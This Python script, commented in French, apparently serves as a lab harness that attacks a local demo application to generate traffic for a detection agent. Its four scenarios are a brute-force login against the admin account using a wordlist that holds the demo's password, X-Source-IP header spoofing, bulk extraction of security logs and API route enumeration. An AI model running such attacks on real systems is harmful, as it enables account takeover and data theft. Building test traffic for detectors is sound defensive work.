"""Attaques reelles contre l'application, via ses routes HTTP.

Aucune de ces attaques ne sort du conteneur : tout cible `http://app:8000`
ou l'equivalent local. Elles n'exploitent que des weaknesses reelles de
l'application, decouvertes par lecture du code.

1. `brute_force`     — pas d'anti-brute-force sur /api/auth/login
2. `usurpation_ip`   — X-Source-IP est falsifiable
3. `exfiltration`    — /api/admin/login-logs?limit=1000 sans limite
4. `enumeration`     — balayage des routes
"""

from __future__ import annotations

import json
import os
import sys
import time
import urllib.error
import urllib.request
from pathlib import Path

BASE = os.environ.get("SENTINELLE_TARGET", "http://127.0.0.1:8010")

PASSWORDS = [
    "admin", "password", "123456", "Admin2026", "admin123",
    "Password1", "Sentinelle", "demo", "root", "toor",
    "Admin#Demo2025", "Admin#Demo2024", "Admin#Demo", "secret",
    "Admin#Demo2026",       # le bon, en dernier
]


def call(method: str, path: str, body: dict | None = None,
         ip: str | None = None, token: str | None = None,
         ua: str = "python-requests/2.31") -> tuple[int, dict]:
    url = f"{BASE}{path}"
    data = json.dumps(body).encode() if body else None
    req = urllib.request.Request(url, data=data, method=method)
    req.add_header("Content-Type", "application/json")
    req.add_header("User-Agent", ua)
    if ip:
        req.add_header("X-Source-IP", ip)
    if token:
        req.add_header("Authorization", f"Bearer {token}")
    try:
        with urllib.request.urlopen(req, timeout=5) as r:
            raw = r.read().decode()
            return r.status, (json.loads(raw) if raw else {})
    except urllib.error.HTTPError as e:
        raw = e.read().decode()
        try:
            return e.code, json.loads(raw)
        except json.JSONDecodeError:
            return e.code, {"raw": raw[:200]}
    except (urllib.error.URLError, TimeoutError) as e:
        return 0, {"error": str(e)}


def brute_force(ip: str = "10.9.9.9", log=print) -> dict:
    """Tente une liste de mots de passe sur le compte admin."""
    log(f"[brute_force] {len(PASSWORDS)} tentatives depuis {ip}")
    attempts, found = 0, None
    for pwd in PASSWORDS:
        status, data = call("POST", "/api/auth/login",
                            {"username": "admin", "password": pwd}, ip=ip)
        attempts += 1
        if status == 200 and data.get("token"):
            found = {"password": pwd, "token": data["token"][:12] + "..."}
            log(f"[brute_force]   SUCCES au mot de passe n°{attempts}")
            break
    return {"tentatives": attempts, "compromis": found is not None, "detail": found}


def usurpation_ip(log=print) -> dict:
    """Montre que X-Source-IP est accepte sans verification."""
    log("[usurpation_ip] se presente comme le poste admin 10.0.0.5")
    status, data = call("POST", "/api/auth/login",
                        {"username": "admin", "password": "faux"}, ip="10.0.0.5")
    log(f"[usurpation_ip]   reponse {status} — l'IP est acceptee sans preuve")
    return {"ip_usurpee": "10.0.0.5", "statut": status}


def exfiltration(ip: str = "10.9.9.9", log=print) -> dict:
    """Extrait le journal de securite par lots de 1000."""
    status, data = call("POST", "/api/auth/login",
                        {"username": "admin", "password": "Admin#Demo2026"}, ip=ip)
    token = data.get("token")
    if not token:
        return {"erreur": "authentification impossible", "statut": status}

    log(f"[exfiltration] extraction du journal depuis {ip}")
    total = 0
    for _ in range(4):
        status, data = call("GET", "/api/admin/login-logs?limit=1000",
                            ip=ip, token=token)
        if status == 200 and isinstance(data, list):
            total += len(data)
    log(f"[exfiltration]   {total} entrees lues")
    return {"entrees_lues": total, "requetes": 4}


def enumeration(ip: str = "10.9.9.9", log=print) -> dict:
    """Balaie les routes a la recherche d'acces."""
    routes = ["/api/clients", "/api/accounts/1", "/api/admin/users",
              "/api/admin/login-logs", "/api/auth/me", "/api/bank/clients",
              "/api/transactions", "/api/users", "/api/config", "/api/admin",
              "/api/accounts/999", "/api/clients/1/transactions"]
    log(f"[enumeration] {len(routes)} routes depuis {ip}")
    codes = {}
    for r in routes:
        status, _ = call("GET", r, ip=ip)
        codes[r] = status
    return {"routes": len(routes), "codes": codes}


SCENARIOS = {
    "brute_force": brute_force,
    "usurpation_ip": usurpation_ip,
    "exfiltration": exfiltration,
    "enumeration": enumeration,
}

# `usurpation_ip` n'est PAS une attaque detectable : elle ne fait qu'une seule
# requete, donc il n'y a aucun pattern a correler. C'est une demonstration de
# vulnerabilite : elle montre que X-Source-IP est accepte sans preuve. L'agent
# ne peut pas la detecter, et c'est normal.
NON_DETECTABLE = {"usurpation_ip"}


def main() -> int:
    which = sys.argv[1] if len(sys.argv) > 1 else "brute_force"
    fn = SCENARIOS.get(which)
    if fn is None:
        print(f"Scenario inconnu. Disponibles : {', '.join(SCENARIOS)}")
        return 1
    result = fn()
    print(json.dumps(result, ensure_ascii=False, indent=2))
    return 0


if __name__ == "__main__":
    raise SystemExit(main())
